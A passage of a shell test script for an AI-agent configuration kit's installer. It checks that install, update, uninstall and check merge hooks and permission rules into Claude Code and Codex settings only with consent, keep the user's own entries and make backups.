  want=$(ls -d "$KIT"/claude/skills/*/ | wc -l | tr -d ' '); got=$(ls -d "$g"/.the-agent-kit/skills/*/ 2>/dev/null | wc -l | tr -d ' ')
  [ ! -d "$g/.the-agent-kit/skills/skills" ] && [ "$got" = "$want" ] && [ -f "$g/.the-agent-kit/claude/performance/settings.json" ] \
    && pass "U16 --print twice keeps one flat skills tree ($got skills) and ships the performance profile" \
    || bad "U16 --print left a nested or stale skills tree ($got of $want, nested=$([ -d "$g/.the-agent-kit/skills/skills" ] && echo yes || echo no))"
  # U16b: every run is a clean reinstall. A file the kit no longer ships goes, at any depth; the
  # user's own state (recommended.json, its backups, the dot-files) stays, and no staging folder is left.
  s="$g/.the-agent-kit"
  mkdir -p "$s/retired-dir"; : > "$s/retired-dir/x"; : > "$s/rules/retired-rule.md"; : > "$s/hooks/retired-hook.py"; : > "$s/retired.md"
  printf '{"items":[],"dismissed":["mine"]}' > "$s/recommended.json"; : > "$s/recommended.json.bak-agent-kit-1"; : > "$s/.tools-check"
  HOME="$g" sh "$KIT/install.sh" --print >/dev/null 2>&1
  [ ! -e "$s/retired-dir" ] && [ ! -e "$s/rules/retired-rule.md" ] && [ ! -e "$s/hooks/retired-hook.py" ] && [ ! -e "$s/retired.md" ] \
    && grep -q '"mine"' "$s/recommended.json" && [ -e "$s/recommended.json.bak-agent-kit-1" ] && [ -e "$s/.tools-check" ] \
    && [ ! -e "$s/.incoming" ] && ! ls -d "$s"/.old-* >/dev/null 2>&1 && [ -f "$s/hooks/command-guard.py" ] && [ -f "$s/git-hooks/pre-commit" ] && [ -f "$s/install.sh" ] \
    && pass "U16b a reinstall removes what the kit no longer ships and keeps the user's state" \
    || bad "U16b stale kit files kept or user state lost: $(ls -a "$s" | tr '\n' ' ')"
  rm -rf "$g"
  # U9: the structural guard U8 cannot be. update_kit must END by exec-ing the downloaded installer -
  # exec replaces the process, so not one more byte is read from the file --print is overwriting.
  # Any refactor that turns this back into a plain call reintroduces the corruption, silently.
  awk '/^update_kit\(\)/,/^}/' "$KIT/install.sh" | grep -q '^ *exec sh -c' \
    && pass "U9 update_kit hands off with exec (self-overwrite guard)" \
    || bad  "U9 update_kit no longer execs - it will read the file --print just overwrote"
fi
cd "$KIT"; rm -rf "$w"

# ---------- MCP reaper: installer dispatch and Windows orphan lifecycle ----------
if [ -n "$PY" ]; then
  (
    orphan_tmp=$(mktemp -d) || exit 2
    # The Python fixture records only processes it starts. Cleanup runs even on failure.
    trap '$PY "$KIT/test/mcp_orphans_cases.py" --cleanup "$orphan_tmp"; rm -rf "$orphan_tmp"' 0
    trap 'exit 1' 1 2 15
    HOME="$orphan_tmp" sh "$KIT/install.sh" tidy --json > "$orphan_tmp/tidy.json" || exit 1
    $PY -c 'import json,sys; assert isinstance(json.load(open(sys.argv[1])), list)' "$orphan_tmp/tidy.json" || exit 1
    HOME="$orphan_tmp" sh "$KIT/install.sh" check > "$orphan_tmp/doctor.txt" 2>&1 || exit 1
    grep -Eq 'OK:   no orphaned MCP processes|WARN: [0-9]+ orphaned MCP processes' "$orphan_tmp/doctor.txt" || exit 1
    echo "PASS: MCP tidy dispatches JSON dry run; check reports orphans"
    case "$(uname -s)" in
      MINGW*|MSYS*|CYGWIN*) $PY "$KIT/test/mcp_orphans_cases.py" --live "$orphan_tmp" || exit 1 ;;
      *) echo "PASS: MCP Windows orphan lifecycle (non-Windows; skipped)" ;;
    esac
  ) || bad "MCP installer or Windows orphan lifecycle"
fi

# ---------- install.sh install (one-command machine setup) ----------
# The installer, run by the user, merges the kit into their settings. It only ever ADDS (plus updating
# the kit's own older entries in place and removing rules it retired), backs up first, refuses a malformed file, and writes nothing
# without consent: a terminal answer, or AGENT_KIT_APPLY=1, which the tool guard asks about.
echo "== the machine half (settings, hooks, skills) =="
if [ -n "$PY" ]; then
  g=$(mktemp -d) || exit 2
  wq() { cygpath -m "$1" 2>/dev/null || printf '%s' "$1"; }
  G=$(wq "$g")
  su() {  # $1 = AGENT_KIT_APPLY value ("" = no consent) -> output in $o, exit code in $src
    src=0; o=$(HOME="$g" USERPROFILE="$G" AGENT_KIT_APPLY="$1" AGENT_KIT_LIB=1 sh -c '. "$0"; setup_machine' "$KIT/install.sh" </dev/null 2>&1) || src=$?
  }
  jq_() { $PY -c "import json,sys; d=json.load(open(sys.argv[1],encoding='utf-8')); print($2)" "$(wq "$1")" 2>/dev/null; }
  gh_() { HOME="$g" git config --global --get core.hooksPath 2>/dev/null; }
  mkdir -p "$g/.claude"
  su ""
  [ ! -e "$g/.claude/settings.json" ] && [ -z "$(gh_)" ] && has 'AGENT_KIT_APPLY' "$o" \
    && pass "M1 no terminal and no consent: nothing written, and it says how to apply" || bad "M1 wrote without consent: $o"
  su 1
  [ "$(jq_ "$g/.claude/settings.json" "any('command-guard.py' in h['command'] for e in d['hooks'].values() for b in e for h in b['hooks'])")" = True ] \
    && [ "$(jq_ "$g/.claude/settings.json" "any('kit-check.py' in h['command'] and '--tool claude' in h['command'] for b in d['hooks']['SessionStart'] for h in b['hooks'])")" = True ] \
    && pass "M2 fresh machine: Claude settings created with the guard and the session-start check" || bad "M2 settings not created: $o"
  case "$(gh_)" in *".the-agent-kit/git-hooks") pass "M2 git hooks turned on (core.hooksPath -> the kit)" ;; *) bad "M2 core.hooksPath not set: [$(gh_)]" ;; esac
  nb=$(ls "$g/.claude/" | grep -c 'bak-agent-kit' || true)
  su 1; nb2=$(ls "$g/.claude/" | grep -c 'bak-agent-kit' || true)
  has 'already' "$o" && [ "$nb" = "$nb2" ] && pass "M3 second run: already set up, nothing written" || bad "M3 re-run not idempotent ($nb -> $nb2): $o"
  cat > "$g/.claude/settings.json" <<'EOF'
{"statusLine":{"type":"command","command":"my-status"},
 "permissions":{"ask":["Bash(foo *)"]},
 "hooks":{"SessionStart":[{"matcher":"startup|resume","hooks":[{"type":"command","command":"headroom init hook ensure"}]},
                          {"matcher":"startup","hooks":[{"type":"command","command":"python3 \"/old/.the-agent-kit/hooks/kit-check.py\""}]}]}}
EOF
  cp "$g/.claude/settings.json" "$g/orig.json"
  su 1
  [ "$(jq_ "$g/.claude/settings.json" "d['statusLine']['command']")" = my-status ] \
    && [ "$(jq_ "$g/.claude/settings.json" "'Bash(foo *)' in d['permissions']['ask']")" = True ] \
    && [ "$(jq_ "$g/.claude/settings.json" "sum('headroom' in h['command'] for b in d['hooks']['SessionStart'] for h in b['hooks'])")" = 1 ] \
    && pass "M4 the user's own settings, rules and hooks are all kept" || bad "M4 user settings lost: $o"
  kc=$(jq_ "$g/.claude/settings.json" "sum('kit-check.py' in h['command'] for b in d['hooks']['SessionStart'] for h in b['hooks'])")
  kt=$(jq_ "$g/.claude/settings.json" "all('--tool claude' in h['command'] for b in d['hooks']['SessionStart'] for h in b['hooks'] if 'kit-check.py' in h['command'])")
  [ "$kc" = 1 ] && [ "$kt" = True ] && pass "M4 an older kit hook is updated in place, not duplicated" || bad "M4 kit hook duplicated or stale (count $kc, current $kt)"
  b=$(ls -t "$g/.claude/"settings.json.bak-agent-kit-* 2>/dev/null | head -1)
  [ -n "$b" ] && cmp -s "$b" "$g/orig.json" && pass "M4 the original was backed up before writing" || bad "M4 no faithful backup"
  # A Git Bash path (/c/x, /tmp/x) works only while Git Bash converts it for Python; with
  # MSYS_NO_PATHCONV=1 Python gets it as is, the guard never starts and Claude Code blocks every call.
  # An earlier install wrote /c/x, so an update respells it rather than calling it the same hook.
  ng=$(cygpath -m "$g" 2>/dev/null || printf '%s' "$g")
  $PY - "$(wq "$g/.claude/settings.json")" <<'PY'
import json, re, sys
p = sys.argv[1]; d = json.load(open(p, encoding='utf-8'))
for ev in d['hooks'].values():
    for b in ev:
        for h in b['hooks']:
            h['command'] = re.sub(r'([A-Za-z]):/', lambda m: '/' + m.group(1).lower() + '/', h['command'])
json.dump(d, open(p, 'w', encoding='utf-8'))
PY
  su 1
  [ "$(jq_ "$g/.claude/settings.json" "sum('$ng/.the-agent-kit/hooks/' in h['command'] for ev in d['hooks'].values() for b in ev for h in b['hooks'])")" = 10 ] \
    && pass "M4 a kit hook with a Git Bash path (/c/...) is rewritten to the native path" || bad "M4 a hook command uses a shell-only path: $(cat "$g/.claude/settings.json")"
  # The same hook spelled with backslashes (C:\x for C:/x) is the same hook: a working file is not
  # rewritten over spelling. Found on a real machine whose entries were merged by hand.
  $PY - "$(wq "$g/.claude/settings.json")" <<'PY'
import json, re, sys
p = sys.argv[1]; d = json.load(open(p, encoding='utf-8'))
for ev in d['hooks'].values():
    for b in ev:
        for h in b['hooks']:
            h['command'] = re.sub(r'([A-Za-z]):/([^"]*)', lambda m: m.group(1) + ':\\' + m.group(2).replace('/', '\\'), h['command'])
json.dump(d, open(p, 'w', encoding='utf-8'))
PY
  cp "$g/.claude/settings.json" "$g/respelled.json"
  su 1
  cmp -s "$g/.claude/settings.json" "$g/respelled.json" && has 'already' "$o" \
    && pass "M4 a kit hook spelled with backslashes is recognised, not rewritten" || bad "M4 path spelling caused a rewrite: $o"
  printf '{ not json' > "$g/.claude/settings.json"
  su 1
  [ "$(cat "$g/.claude/settings.json")" = '{ not json' ] && [ "$src" != 0 ] && has 'settings.json' "$o" \
    && pass "M5 a malformed settings file is refused and left untouched" || bad "M5 malformed file handled wrongly (rc=$src): $o"
  printf '{}' > "$g/.claude/settings.json"
  mkdir -p "$g/.codex"
  printf 'model = "x"\n\n[projects.a]\ntrust_level = "trusted"\n' > "$g/.codex/config.toml"
  su 1
  t=$($PY -c "import tomllib,sys; d=tomllib.load(open(sys.argv[1],'rb')); print(d.get('approval_policy'), d.get('approvals_reviewer'), d.get('sandbox_mode'), d['sandbox_workspace_write']['network_access'], d['projects']['a']['trust_level'], d['model'])" "$(wq "$g/.codex/config.toml")" 2>&1)
  [ "$t" = "on-request auto_review workspace-write True trusted x" ] && pass "M6 Codex config: kit settings added at top level, the user's tables unchanged" || bad "M6 Codex config wrong: [$t] $o"
  [ "$(jq_ "$g/.codex/hooks.json" "any('command-guard.py' in h['command'] and '--decision deny' in h['command'] for b in d['hooks']['PreToolUse'] for h in b['hooks'])")" = True ] \
    && pass "M6 Codex hooks.json created with the guard" || bad "M6 Codex guard not wired: $o"
  # Codex runs a new or changed hook only after the user trusts it in /hooks (it stores a hash of each
  # definition), so a setup that wrote one and said nothing left the guard silently off.
  has 'run /hooks and trust' "$o" && pass "M15 a Codex hook change tells the user to trust it in /hooks" || bad "M15 no /hooks trust step after a Codex hook change: $o"
  # Codex runs a hook on Windows through cmd.exe (%COMSPEC% /C), where a Git Bash path such as /c/Users/...
  # is not found, so the guard and the session check never ran (seen live 2026-10-22). Its commands carry
  # the native path, and an entry in the Git Bash spelling is corrected, not kept as "the same hook".
  cn="all('$G/.the-agent-kit/hooks/' in h['command'] for e in d['hooks'].values() for b in e for h in b['hooks'])"
  [ "$(jq_ "$g/.codex/hooks.json" "$cn")" = True ] \
    && pass "M14 Codex hook commands name the kit by its native path" || bad "M14 Codex hooks not in native form: $(cat "$g/.codex/hooks.json")"
  $PY - "$(wq "$g/.codex/hooks.json")" <<'EOF'
import json, re, sys
p = sys.argv[1]; d = json.load(open(p, encoding='utf-8'))
for ev in d['hooks'].values():
    for b in ev:
        for h in b['hooks']:
            h['command'] = re.sub(r'([A-Za-z]):/', lambda m: '/' + m.group(1).lower() + '/', h['command'])
json.dump(d, open(p, 'w', encoding='utf-8'))
EOF
  su 1
  [ "$(jq_ "$g/.codex/hooks.json" "$cn")" = True ] \
    && [ "$(jq_ "$g/.codex/hooks.json" "sum('command-guard.py' in h['command'] for b in d['hooks']['PreToolUse'] for h in b['hooks'])")" = 1 ] \
    && pass "M14 a Codex hook in the Git Bash spelling is corrected in place" || bad "M14 Git Bash spelling kept or duplicated: $(cat "$g/.codex/hooks.json")"
  printf 'approval_policy = "never"\n[projects.a]\ntrust_level = "trusted"\n' > "$g/.codex/config.toml"
  su 1
  t=$($PY -c "import tomllib,sys; print(tomllib.load(open(sys.argv[1],'rb'))['approval_policy'])" "$(wq "$g/.codex/config.toml")" 2>&1)
  [ "$t" = never ] && pass "M7 a setting the user already chose is kept, not overwritten" || bad "M7 user's approval_policy overwritten: [$t]"
  # The machine helper itself refuses to write without consent, so running it directly is no way around it.
  printf '{}' > "$g/.claude/settings.json"
  mrc=0; m=$(AGENT_KIT_APPLY= $PY "$KIT/setup/machine.py" install --home "$G" --share "$(wq "$g/.the-agent-kit")" --share-cmd x --py python --apply 2>&1) || mrc=$?
  [ "$(cat "$g/.claude/settings.json")" = '{}' ] && [ "$mrc" != 0 ] \
    && pass "M11 machine.py --apply without AGENT_KIT_APPLY=1 refuses and writes nothing" || bad "M11 helper wrote without consent (rc=$mrc): $m"
  # Ownership is strict: a user's own command that merely mentions a kit script is theirs, and a block
  # the kit shares with a user hook keeps the user's matcher.
  cat > "$g/.claude/settings.json" <<'EOF'
{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"bash ~/wrap.sh && python3 ~/.the-agent-kit/hooks/command-guard.py --decision ask","timeout":99}]}],
 "SessionStart":[{"matcher":"startup|resume","hooks":[{"type":"command","command":"headroom init hook ensure"},{"type":"command","command":"python3 \"/old/.the-agent-kit/hooks/kit-check.py\""}]}]}}
EOF
  su 1
  [ "$(jq_ "$g/.claude/settings.json" "[h for b in d['hooks']['PreToolUse'] for h in b['hooks'] if 'wrap.sh' in h['command']][0]['timeout']")" = 99 ] \
    && pass "M12 a user's wrapped command that mentions a kit script is left untouched" || bad "M12 user's wrapper clobbered: $o"
  [ "$(jq_ "$g/.claude/settings.json" "[b['matcher'] for b in d['hooks']['SessionStart'] if any('headroom' in h['command'] for h in b['hooks'])][0]")" = 'startup|resume' ] \
    && [ "$(jq_ "$g/.claude/settings.json" "sum('kit-check.py' in h['command'] for b in d['hooks']['SessionStart'] for h in b['hooks'])")" = 1 ] \
    && pass "M12 a shared block keeps the user's matcher; the old kit hook moves out, not duplicated" || bad "M12 shared block mutated: $o"
  # Claude Code ignores Write(...) rules and warns on each one ("Edit rules cover all file-editing tools").
  # The kit shipped two; install retires exactly those, with the usual consent and backup.
  grep -q 'Write(' "$KIT/claude/settings.json" && bad "M13 the template still ships a Write(...) rule" \
    || pass "M13 the template ships no Write(...) rule (Edit rules cover every file-editing tool)"
  printf '{"permissions":{"ask":["Bash(foo *)"]}}' > "$g/.claude/settings.json"
  su 1   # a current install, then the two rules an older kit added, and one of the user's own
  $PY - "$(wq "$g/.claude/settings.json")" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding='utf-8')); ask = d['permissions']['ask']
ask += [r for r in ("Write(**/AGENTS.md)", "Write(**/CLAUDE.md)", "Write(**/mine.md)", "Bash(npx *)", "Bash(npm ci)") if r not in ask]
d['permissions']['deny'].append("Write(**/CLAUDE.md)")   # the kit only shipped them in ask: a deny is the user's
json.dump(d, open(p, 'w', encoding='utf-8'))
EOF
  d=$(cd "$g" && HOME="$g" USERPROFILE="$G" sh "$KIT/install.sh" check 2>&1)
  has 'WARN: .*machine-wide.*- run: .*install.sh' "$d" && pass "M13 check flags the kit's retired Write rules" || bad "M13 check silent about retired rules: $(printf '%s' "$d" | grep -i setting)"
  rm -f "$g/.claude/"settings.json.bak-agent-kit-*
  su 1
  [ "$(jq_ "$g/.claude/settings.json" "[r for r in d['permissions']['ask'] if r.startswith('Write(')]")" = "['Write(**/mine.md)']" ] \
    && [ "$(jq_ "$g/.claude/settings.json" "'Bash(foo *)' in d['permissions']['ask']")" = True ] \
    && [ "$(jq_ "$g/.claude/settings.json" "'Write(**/CLAUDE.md)' in d['permissions']['deny']")" = True ] \
    && ls "$g/.claude/"settings.json.bak-agent-kit-* >/dev/null 2>&1 \
    && pass "M13 install removes the kit's two Write rules, keeps the user's, backs up first" || bad "M13 retired rules not handled: $o"
  # The tool-runner and install ask rules prompted on everyday commands (npx vitest, npm ci) with no time
  # limit in every mode, which stalled unattended runs. The guard asks on adding a dependency instead.
  [ "$(jq_ "$g/.claude/settings.json" "[r for r in d['permissions']['ask'] if r.startswith('Bash(')]")" = "['Bash(foo *)']" ] \
    && pass "M13 install removes the retired npx and install asks, keeps the user's own Bash rule" || bad "M13 noisy ask rules kept: $(jq_ "$g/.claude/settings.json" "d['permissions']['ask']")"
  su 1
  has 'already' "$o" && pass "M13 a second run is already current" || bad "M13 retiring is not idempotent: $o"
  # M16: the template turns off Claude Code's own commit and pull-request instructions (AGENTS.md Section 7
  # carries the kit's; the built-in ones competed with it and add the attribution trailer) and makes the
  # guard fail closed. An install that already has the guard gains the new field in place; a value the
  # user set themselves is kept.
  printf '{}' > "$g/.claude/settings.json"
  su 1
  guard_field() { jq_ "$g/.claude/settings.json" "[h for b in d['hooks']['PreToolUse'] for h in b['hooks'] if 'command-guard.py' in h['command']][0].get('$1')"; }
  [ "$(jq_ "$g/.claude/settings.json" "d['includeGitInstructions']")" = False ] && [ "$(guard_field onFailure)" = block ] \
    && [ "$(jq_ "$g/.claude/settings.json" "d['autoCompactWindow']")" = 600000 ] \
    && pass "M16 fresh install: includeGitInstructions off, the guard fails closed, the compaction window set" || bad "M16 template keys missing: $o"
  $PY - "$(wq "$g/.claude/settings.json")" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding='utf-8'))
d['includeGitInstructions'] = True
d['autoCompactWindow'] = 300000
for b in d['hooks']['PreToolUse']:
    for h in b['hooks']:
        if 'command-guard.py' in h['command']: h.pop('onFailure', None); h['timeout'] = 7
json.dump(d, open(p, 'w', encoding='utf-8'))
EOF
  su 1
  [ "$(jq_ "$g/.claude/settings.json" "d['includeGitInstructions']")" = True ] && [ "$(guard_field onFailure)" = block ] && [ "$(guard_field timeout)" = 7 ] \
    && [ "$(jq_ "$g/.claude/settings.json" "d['autoCompactWindow']")" = 300000 ] \
    && pass "M16 an existing guard hook gains onFailure in place; the user's own values are kept" || bad "M16 field merge wrong: $(cat "$g/.claude/settings.json")"
  su 1; has 'already' "$o" && pass "M16 a second run is already current" || bad "M16 field merge not idempotent: $o"
  $PY - "$(wq "$g/.claude/settings.json")" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding='utf-8'))
for b in d['hooks']['PreToolUse']:
    for h in b['hooks']:
        if 'command-guard.py' in h['command']: h['onFailure'] = 'continue'
json.dump(d, open(p, 'w', encoding='utf-8'))
EOF
  su 1
  [ "$(guard_field onFailure)" = continue ] && has 'already' "$o" \
    && pass "M16 a value the user set for a field the kit also sets is the opt-out: kept, nothing rewritten" || bad "M16 user's onFailure overwritten: $(guard_field onFailure) $o"
  # M17: the guard also covers Claude Code's PowerShell tool. An install whose guard block still has the
  # kit's old "Bash" matcher gains it; a matcher the user chose is kept.
  guard_matcher() { jq_ "$g/.claude/settings.json" "[b.get('matcher') for b in d['hooks']['PreToolUse'] if any('command-guard.py' in h['command'] for h in b['hooks'])][0]"; }
  set_matcher() { $PY -c "import json,sys;p=sys.argv[1];d=json.load(open(p,encoding='utf-8'))
for b in d['hooks']['PreToolUse']:
    if any('command-guard.py' in h['command'] for h in b['hooks']): b['matcher']=sys.argv[2]
json.dump(d,open(p,'w',encoding='utf-8'))" "$(wq "$g/.claude/settings.json")" "$1"; }
  set_matcher Bash; su 1
  [ "$(guard_matcher)" = 'Bash|PowerShell' ] && has 'matcher' "$o" \
    && pass "M17 the guard's old Bash matcher widens to Bash|PowerShell" || bad "M17 matcher not widened: $(guard_matcher) $o"
  set_matcher 'Bash|Shell'; su 1
  [ "$(guard_matcher)" = 'Bash|Shell' ] && pass "M17 a matcher the user chose is kept" || bad "M17 user's matcher overwritten: $(guard_matcher)"
  set_matcher 'Bash|PowerShell'
  # M17b: the session-start check also runs when a session is resumed. An install whose block still has
  # the kit's old "startup" matcher gains it; a matcher the user chose is kept.
  ss_matcher() { jq_ "$g/.claude/settings.json" "[b.get('matcher') for b in d['hooks']['SessionStart'] if any('kit-check.py' in h['command'] for h in b['hooks'])][0]"; }
  set_ss() { $PY -c "import json,sys;p=sys.argv[1];d=json.load(open(p,encoding='utf-8'))
for b in d['hooks']['SessionStart']:
    if any('kit-check.py' in h['command'] for h in b['hooks']): b['matcher']=sys.argv[2]
json.dump(d,open(p,'w',encoding='utf-8'))" "$(wq "$g/.claude/settings.json")" "$1"; }
  m0=$(ss_matcher); set_ss startup; su 1; m1=$(ss_matcher); set_ss clear; su 1; m2=$(ss_matcher); set_ss 'startup|resume'
  m3=$(jq_ "$g/.codex/hooks.json" "[b.get('matcher') for b in d['hooks']['SessionStart'] if any('kit-check.py' in h['command'] for h in b['hooks'])][0]")
  [ "$m0" = 'startup|resume' ] && [ "$m1" = 'startup|resume' ] && [ "$m2" = clear ] && [ "$m3" = 'startup|resume' ] \
    && pass "M17b the session-start check runs on resume too: a fresh install has it (Codex as well), the old matcher widens, a chosen one is kept" || bad "M17b session-start matcher wrong: fresh=$m0 widened=$m1 chosen=$m2 codex=$m3"
  HOME="$g" git config --global core.hooksPath .husky
  su 1
  [ "$(gh_)" = .husky ] && has 'is .husky' "$o" \
    && pass "M8 git hooks owned by another tool are left alone, and it says so" || bad "M8 foreign core.hooksPath changed: [$(gh_)]"
  # check covers everything the kit installs, git's core.hooksPath included, so it stays set here.
  d=$(cd "$g" && HOME="$g" USERPROFILE="$G" sh "$KIT/install.sh" check 2>&1)
  has "machine-wide entries: installed and current" "$d" && ! has 'WARN: .*machine-wide' "$d" && pass "M9 check confirms the kit's entries are installed" || bad "M9 check misreports current settings: $(printf '%s' "$d" | grep -i -E "entries|setting")"
  printf '{}' > "$g/.claude/settings.json"
  d=$(cd "$g" && HOME="$g" USERPROFILE="$G" sh "$KIT/install.sh" check 2>&1)
  has 'WARN: .*machine-wide.*- run: .*install.sh' "$d" && pass "M9 check warns when the settings are missing the kit" || bad "M9 check silent about missing settings"
  rm -rf "$g"
else
  bad "no python - install.sh install NOT tested"
fi
# update runs the downloaded installer's `install`, and tells it to go on to the listed projects. Kits
# 0.6.0 to 0.9.0 read the `# cli:` line in the installer they download and hand over with --setup, which no
# longer exists, when it is missing: without the line their update would stop at "Unknown mode".
uk=$(awk '/^update_kit\(\)/,/^}/' "$KIT/install.sh")
printf '%s' "$uk" | grep -qF 'sh "$1/install.sh" install' \
  && printf '%s' "$uk" | grep -qF 'AGENT_KIT_UPDATE=1; export AGENT_KIT_UPDATE' \
  && grep -q '^# cli: install update uninstall check' "$KIT/install.sh" \
  && pass "M10 update hands over to the downloaded installer's install, and the line older kits look for is still there" \
  || bad "M10 update does not hand over to install, or the cli line older kits read is gone"

# ---------- the four commands: install, update, uninstall, check ----------
# install = the machine, then the project it runs in, then check; uninstall = the project, the machine and
# the kit's folder, asked first and checked after. A temp HOME: the real one is never touched.
echo "== install / uninstall / check =="
if [ -n "$PY" ]; then
  wq() { cygpath -m "$1" 2>/dev/null || printf '%s' "$1"; }
  c=$(mktemp -d) || exit 2; C=$(wq "$c"); mkdir -p "$c/.claude" "$c/plain" "$c/proj" "$c/lean"
  run_() {  # $1 = folder, $2 = AGENT_KIT_APPLY ("" = no consent), then the arguments -> $o, $rc
    d_=$1; a_=$2; shift 2
    rc=0; o=$(cd "$d_" && env HOME="$c" USERPROFILE="$C" AGENT_KIT_APPLY="$a_" sh "$KIT/install.sh" "$@" </dev/null 2>&1) || rc=$?
  }
  guard_in() { grep -q 'command-guard.py' "$c/.claude/settings.json" 2>/dev/null; }
  run_ "$c/plain" 1
  [ "$rc" = 0 ] && guard_in && [ -z "$(ls -A "$c/plain")" ] && has 'No project here' "$o" && has 'check (doctor)' "$o" \
    && pass "C1 install outside a git repo sets up the machine, writes nothing where it ran, and ends with check" \
    || bad "C1 install outside a repo wrong (rc=$rc): $(printf '%s' "$o" | tail -5)"
  # A copy of the checkout, so a regression here cannot write into the real one.
  mkdir "$c/kc" && (cd "$KIT" && cp -r install.sh AGENTS.md CLAUDE.md hooks claude codex setup "$c/kc/") \
    && (cd "$c/kc" && git init -q && git -c core.autocrlf=false add -A 2>/dev/null \
        && git -c user.email=t@e.com -c user.name=T commit -qm kit) || exit 2
  rc=0; o=$(cd "$c/kc" && env HOME="$c" USERPROFILE="$C" AGENT_KIT_APPLY=1 sh "$c/kc/install.sh" </dev/null 2>&1) || rc=$?
  [ -z "$(git -C "$c/kc" status --porcelain)" ] && has 'No project here' "$o" \
    && pass "C2 install from the kit's own checkout writes nothing into it" || bad "C2 install wrote into the kit checkout: $(git -C "$c/kc" status --porcelain | head -5)"
  # C2b: update runs a downloaded installer from a temp clone, so "the kit's own checkout" cannot mean the
  # folder the installer sits in: another copy of the installer, run inside a checkout, must leave it alone.
  run_ "$c/kc" 1
  [ -z "$(git -C "$c/kc" status --porcelain)" ] && has 'No project here' "$o"     && pass "C2b an installer from elsewhere, run inside a kit checkout, writes nothing into it" || bad "C2b a kit checkout was installed into as a project: $(git -C "$c/kc" status --porcelain | head -5)"
  # The repo keeps its hooks in .git/hooks although the machine sets a global core.hooksPath.
  (cd "$c/proj" && git init -q && git config core.hooksPath .git/hooks) || exit 2
  run_ "$c/proj" 1
  [ "$rc" = 0 ] && [ -f "$c/proj/.agents/the-agent-kit.json" ] && grep -q 'PROJECT-CONFIG:START' "$c/proj/AGENTS.md" \
    && [ -f "$c/proj/.claude/rules/tests.md" ] && cmp -s "$KIT/hooks/pre-commit" "$c/proj/.git/hooks/pre-commit" \
    && has "the kit's files in this project: current" "$o" \
    && pass "C3 install inside a repo sets up the machine and the project (rules, record, git hooks), then checks both" \
    || bad "C3 install in a repo wrong (rc=$rc): $(printf '%s' "$o" | tail -8)"
  (cd "$c/lean" && git init -q) || exit 2
  run_ "$c/lean" 1 install --lean
  [ "$rc" = 0 ] && grep -q 'universal rules live in your global' "$c/lean/AGENTS.md" && [ -f "$c/lean/.agents/the-agent-kit.json" ] \
    && pass "C4 install --lean gives the project the stub that extends the global rules" || bad "C4 --lean wrong (rc=$rc): $(printf '%s' "$o" | tail -5)"
  # C4b: a plain install in a lean project (what `update` runs, and what it tells you to run) keeps the
  # stub's record, so the kit still knows it wrote AGENTS.md.
  seed_in() { $PY -c 'import json,sys; r=json.load(open(sys.argv[1])); sys.exit(0 if any(e.get("kind")=="seed" and e.get("path")=="AGENTS.md" for e in r.get("entries",r.get("files",[]))) else 1)' "$(wq "$c/lean/.agents/the-agent-kit.json")"; }
  seed_in; s1=$?
  run_ "$c/lean" 1
  [ "$s1" = 0 ] && [ "$rc" = 0 ] && seed_in && grep -q 'universal rules live in your global' "$c/lean/AGENTS.md" \
    && pass "C4b a plain install in a lean project keeps the stub and its record" \
    || bad "C4b plain install in a lean project dropped the stub's record (before=$s1, rc=$rc)"
  run_ "$c/proj" "" check
  [ "$rc" = 0 ] && has "files in this project: current" "$o" && has "machine-wide entries: installed and current" "$o" \
    && pass "C5 check reports the machine's and the project's records current" || bad "C5 check wrong (rc=$rc): $(printf '%s' "$o" | grep -E 'WARN|FAIL|entries|files in')"
  printf 'edited\n' >> "$c/proj/.claude/rules/tests.md"; run_ "$c/proj" "" check
  has "files in this project are not this kit's - run: .*install.sh here" "$o" && pass "C5b check names a kit file that is no longer the kit's, and what to run" \
    || bad "C5b check silent about a changed kit file: $(printf '%s' "$o" | grep -E 'WARN|files in')"
  cp "$KIT/claude/rules/tests.md" "$c/proj/.claude/rules/tests.md"
  run_ "$c/proj" "" uninstall
  [ -d "$c/.the-agent-kit" ] && [ -f "$c/proj/AGENTS.md" ] && guard_in && has 'AGENT_KIT_APPLY' "$o" \
    && pass "C7 uninstall without consent changes nothing, and says how to go ahead" || bad "C7 uninstall acted without consent: $o"
  printf '#!/bin/sh\nexit 0\n' > "$c/proj/.git/hooks/commit-msg"   # another tool's hook: not the kit's
  run_ "$c/proj" 1 uninstall
  [ "$rc" = 0 ] && [ ! -e "$c/.the-agent-kit" ] && ! guard_in && [ -z "$(HOME="$c" git config --global --get core.hooksPath)" ] \
    && [ ! -e "$c/proj/AGENTS.md" ] && [ ! -e "$c/proj/CLAUDE.md" ] && [ ! -e "$c/proj/.claude/rules" ] && [ ! -e "$c/proj/.agents/the-agent-kit.json" ] \
    && [ ! -e "$c/proj/.git/hooks/pre-commit" ] && [ -f "$c/proj/.git/hooks/commit-msg" ] && has 'Verified: nothing the kit installed is left' "$o" \
    && pass "C8 uninstall removes the project's kit files, its exact-copy git hooks, the machine's entries and the kit's folder; another tool's hook stays" \
    || bad "C8 uninstall wrong (rc=$rc): $(printf '%s' "$o" | tail -8); left: $(cd "$c/proj" && ls -A)"
  run_ "$c/proj" 1 uninstall
  [ "$rc" = 0 ] && has "nothing of the kit's is installed here" "$o" && pass "C9 a second uninstall finds nothing to do" || bad "C9 second uninstall: $o"
  # An entry you changed is kept, and may still run the guard from the kit's folder: the folder stays too.
  run_ "$c/plain" 1
  $PY - "$(wq "$c/.claude/settings.json")" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding="utf-8"))
for b in d["hooks"]["PreToolUse"]:
    for h in b["hooks"]:
        if "command-guard.py" in h["command"]:
            h["timeout"] = 77
json.dump(d, open(p, "w", encoding="utf-8"), indent=2)
EOF
  run_ "$c/plain" 1 uninstall
  [ -f "$c/.the-agent-kit/hooks/command-guard.py" ] && [ -f "$c/.the-agent-kit/.install-record.json" ] && guard_in && has "Kept $c/.the-agent-kit" "$o" \
    && pass "C10 uninstall keeps the kit's folder while an entry you changed still runs the guard from it" \
    || bad "C10 uninstall removed the guard under a kept entry (rc=$rc): $(printf '%s' "$o" | tail -5)"
  rm -rf "$c"
  # C11-C13: what a repo controls (its own core.hooksPath, its record) never reaches outside it.
  c=$(mktemp -d) || exit 2; C=$(wq "$c"); mkdir -p "$c/.claude" "$c/out" "$c/hp"
